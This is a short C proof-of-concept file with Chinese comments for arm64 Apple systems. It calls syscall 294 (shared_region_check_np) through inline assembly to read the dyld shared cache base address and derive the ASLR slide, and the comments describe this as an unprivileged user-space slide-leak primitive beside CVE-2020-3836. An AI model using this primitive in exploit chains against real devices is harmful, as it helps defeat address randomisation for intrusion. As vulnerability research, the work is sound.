// f12slide.c - 调 shared_region_check_np (syscall 294) 拿当前进程 dyld cache slid 基址
// 这验证 CVE-2020-3836 之外的另一条 slide 泄漏原语：无需特权、纯用户态 syscall
// 预期：返回 0x180000000 + dyld_cache_slide
typedef unsigned int mach_port_t;

#define SYS_write 4
#define SYS_exit 1
#define SYS_shared_region_check_np 294

static long sc(long n, long a, long b, long c, long d, long e, long f) {
    register long x16 __asm__("x16") = n;
    register long x0  __asm__("x0")  = a;
    register long x1  __asm__("x1")  = b;
    register long x2  __asm__("x2")  = c;
    register long x3  __asm__("x3")  = d;
    register long x4  __asm__("x4")  = e;
    register long x5  __asm__("x5")  = f;
    __asm__ volatile("svc #0x80\n\t"
                     "b.cc 1f\n\t"
                     "neg x0, x0\n\t"
                     "1:\n\t"
                     : "+r"(x0)
                     : "r"(x16), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
                     : "memory", "cc");
    return x0;
}

static char obuf[4096];
static int op;
static void oputs(const char *s) { while (*s && op < 4000) obuf[op++] = *s++; }
static void ohex64(unsigned long long v) {
    char h[] = "0123456789abcdef";
    char buf[20]; int i;
    buf[0]='0'; buf[1]='x';
    for (i=0;i<16;i++) buf[2+i]=h[(v>>((15-i)*4))&0xf]; buf[18]=0;
    oputs(buf);
}
static void odec(long v) {
    char buf[32]; int i=30; int neg=0; buf[31]=0;
    if (v<0){neg=1;v=-v;}
    do { buf[i--]='0'+(v%10); v/=10; } while (v && i>0);
    if (neg) buf[i--]='-';
    oputs(&buf[i+1]);
}
static void oflush(void){ if(op){sc(SYS_write,1,(long)obuf,op,0,0,0); op=0;} }

int main(void) {
    unsigned long long start_address = 0;
    long ret = sc(SYS_shared_region_check_np, (long)&start_address, 0, 0, 0, 0, 0);

    oputs("shared_region_check_np ret = ");
    odec(ret); oputs("\n");
    oputs("start_address (slid cache base) = ");
    ohex64(start_address); oputs("\n");

    // 计算 slide（假设 cache __TEXT 静态基址 0x180000000）
    unsigned long long slide = start_address - 0x180000000ULL;
    oputs("dyld cache slide = ");
    ohex64(slide); oputs("\n");
    oflush();
    return 0;
}
